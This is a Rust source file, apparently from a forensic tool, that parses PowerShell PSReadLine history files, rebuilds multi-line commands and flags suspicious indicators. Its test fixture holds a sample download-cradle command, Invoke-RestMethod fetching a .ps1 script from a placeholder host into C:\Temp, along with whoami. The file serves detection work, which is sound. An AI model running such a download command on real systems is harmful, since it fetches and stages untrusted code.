//! Parser for Windows PowerShell PSReadLine history files (`ConsoleHost_history.txt` and `*_history.txt`).

use std::sync::atomic::{AtomicBool, Ordering};

use crate::{
    PluginError,
    indicators::CommandIndicators,
    text::{TextEncoding, extract_user_profile, path_basename, split_lines_numbered},
};

/// Single reconstructed command entry from a PSReadLine history file.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct HistoryCommand {
    pub command: String,
    pub line_start: u64,
    pub line_end: u64,
    pub multiline: bool,
    pub indicators: CommandIndicators,
}

/// Parsed PSReadLine history result.
#[derive(Debug, Clone)]
pub struct ParsedPsReadLine {
    pub user_profile: Option<String>,
    pub host_name: Option<String>,
    pub encoding: TextEncoding,
    pub commands: Vec<HistoryCommand>,
    pub total_lines: u64,
    pub truncated: bool,
}

/// Derive PowerShell host name from a PSReadLine history filename.
/// Examples:
/// - `ConsoleHost_history.txt` -> `Some("ConsoleHost")`
/// - `Visual Studio Code Host_history.txt` -> `Some("Visual Studio Code Host")`
pub fn extract_host_name(basename: &str) -> Option<String> {
    let lower = basename.to_ascii_lowercase();
    let stem = if lower.ends_with("_history.txt") {
        &basename[..basename.len() - "_history.txt".len()]
    } else if lower.ends_with(".txt") {
        &basename[..basename.len() - ".txt".len()]
    } else {
        basename
    };
    let trimmed = stem.trim();
    (!trimmed.is_empty()).then(|| trimmed.to_owned())
}

/// Returns true if the line ends with an odd number of PowerShell backtick continuation characters.
fn has_continuation_backtick(line: &str) -> bool {
    let trailing = line.bytes().rev().take_while(|&b| b == b'`').count();
    trailing % 2 == 1
}

/// Parse decoded PSReadLine history text, reconstructing multi-line backtick-continued commands
/// with exact 1-based `line_start` / `line_end` provenance.
pub fn parse_psreadline(
    text: &str,
    source_path: &str,
    encoding: TextEncoding,
    max_commands: usize,
    cancelled: &AtomicBool,
) -> Result<ParsedPsReadLine, PluginError> {
    let lines = split_lines_numbered(text);
    let total_lines = lines.len() as u64;
    let user_profile = extract_user_profile(source_path);
    let host_name = extract_host_name(path_basename(source_path));

    let mut commands = Vec::new();
    let mut truncated = false;
    let mut pending: Option<(u64, String)> = None;
    let mut last_line_no = 0u64;

    for (index, &(line_no, line)) in lines.iter().enumerate() {
        if index % 256 == 0 && cancelled.load(Ordering::Relaxed) {
            return Err(PluginError::Cancelled);
        }
        last_line_no = line_no;

        let continues = has_continuation_backtick(line);
        match pending.take() {
            None => {
                if !continues && line.trim().is_empty() {
                    continue;
                }
                if continues {
                    let piece = &line[..line.len() - 1];
                    pending = Some((line_no, piece.to_owned()));
                } else {
                    if commands.len() >= max_commands {
                        truncated = true;
                        break;
                    }
                    let indicators = CommandIndicators::detect(line);
                    commands.push(HistoryCommand {
                        command: line.to_owned(),
                        line_start: line_no,
                        line_end: line_no,
                        multiline: false,
                        indicators,
                    });
                }
            }
            Some((start_line, mut acc)) => {
                acc.push('\n');
                if continues {
                    acc.push_str(&line[..line.len() - 1]);
                    pending = Some((start_line, acc));
                } else {
                    acc.push_str(line);
                    if commands.len() >= max_commands {
                        truncated = true;
                        break;
                    }
                    let indicators = CommandIndicators::detect(&acc);
                    commands.push(HistoryCommand {
                        command: acc,
                        line_start: start_line,
                        line_end: line_no,
                        multiline: line_no > start_line,
                        indicators,
                    });
                }
            }
        }
    }

    if !truncated && let Some((start_line, acc)) = pending {
        if !acc.trim().is_empty() {
            if commands.len() >= max_commands {
                truncated = true;
            } else {
                let indicators = CommandIndicators::detect(&acc);
                commands.push(HistoryCommand {
                    command: acc,
                    line_start: start_line,
                    line_end: last_line_no.max(start_line),
                    multiline: last_line_no > start_line,
                    indicators,
                });
            }
        }
    }

    Ok(ParsedPsReadLine {
        user_profile,
        host_name,
        encoding,
        commands,
        total_lines,
        truncated,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn reconstructs_multiline_backtick_commands_with_exact_lines() {
        let input = concat!(
            "Get-Date\r\n",
            "\r\n",
            "Invoke-RestMethod `\r\n",
            "  -Uri \"https://example.invalid/a.ps1\" `\r\n",
            "  -OutFile C:\\Temp\\a.ps1\r\n",
            "Write-Output \"escaped ``\"\r\n",
            "whoami\r\n"
        );
        let cancelled = AtomicBool::new(false);
        let parsed = parse_psreadline(
            input,
            r"C:\Users\Alice\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt",
            TextEncoding::Utf8,
            50_000,
            &cancelled,
        )
        .unwrap();

        assert_eq!(parsed.user_profile.as_deref(), Some("Alice"));
        assert_eq!(parsed.host_name.as_deref(), Some("ConsoleHost"));
        assert!(!parsed.truncated);
        assert_eq!(parsed.commands.len(), 4);

        assert_eq!(parsed.commands[0].command, "Get-Date");
        assert_eq!(parsed.commands[0].line_start, 1);
        assert_eq!(parsed.commands[0].line_end, 1);
        assert!(!parsed.commands[0].multiline);

        assert_eq!(
            parsed.commands[1].command,
            "Invoke-RestMethod \n  -Uri \"https://example.invalid/a.ps1\" \n  -OutFile C:\\Temp\\a.ps1"
        );
        assert_eq!(parsed.commands[1].line_start, 3);
        assert_eq!(parsed.commands[1].line_end, 5);
        assert!(parsed.commands[1].multiline);
        assert!(parsed.commands[1].indicators.has_download_cradle);

        // Even number of backticks is NOT a continuation.
        assert_eq!(parsed.commands[2].command, "Write-Output \"escaped ``\"");
        assert_eq!(parsed.commands[2].line_start, 6);
        assert_eq!(parsed.commands[2].line_end, 6);

        assert_eq!(parsed.commands[3].command, "whoami");
        assert_eq!(parsed.commands[3].line_start, 7);
        assert_eq!(parsed.commands[3].line_end, 7);
    }

    #[test]
    fn custom_host_name_extraction() {
        assert_eq!(
            extract_host_name("Visual Studio Code Host_history.txt").as_deref(),
            Some("Visual Studio Code Host")
        );
        assert_eq!(
            extract_host_name("Windows PowerShell ISE Host_history.txt").as_deref(),
            Some("Windows PowerShell ISE Host")
        );
    }
}
